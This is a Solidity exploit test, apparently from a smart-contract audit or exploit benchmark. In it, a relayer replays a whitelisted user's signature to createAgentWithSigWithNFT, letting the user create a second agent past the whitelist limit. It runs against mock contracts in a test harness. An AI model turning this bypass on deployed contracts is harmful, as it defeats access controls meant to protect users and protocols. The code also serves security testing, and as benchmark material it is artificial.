// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L11_r1 is ExhibitHarness {
    uint256 internal constant USER_PK = 0xA11CE;
    address internal user;
    address internal relayer;
    MockERC721 internal nft;
    bytes32 internal projectId2;

    string internal constant PROPOSAL2 = "base64Proposal2";
    string internal constant SERVER2 = "https://server2";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupFirstAgent();
        _attackSecondAgentViaSig();
    }

    function _setupFirstAgent() private {
        user = vm.addr(USER_PK);
        relayer = address(0xBEEF);

        _victim(user);
        _attacker(relayer);
        _protocol(address(blueprint));

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(user);

        nft.mint(user, 1);
        nft.mint(user, 2);

        bytes32 projectId1 = keccak256("project1");

        vm.prank(user);
        blueprint.createAgentWithWhitelistUsers(
            projectId1,
            "base64Proposal1",
            address(0),
            "https://server1",
            1
        );
    }

    function _attackSecondAgentViaSig() private {
        projectId2 = keccak256("project2");

        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId2, PROPOSAL2, SERVER2);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(USER_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)")),
            projectId2,
            PROPOSAL2,
            address(0),
            SERVER2,
            sig,
            2
        );

        vm.prank(relayer);
        bool ok = _bypass("pickupWhitelistUserCreatesSecondAgentViaSig", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(blueprint.getLatestUserProjectID(user), projectId2, "second agent not created");
    }
}
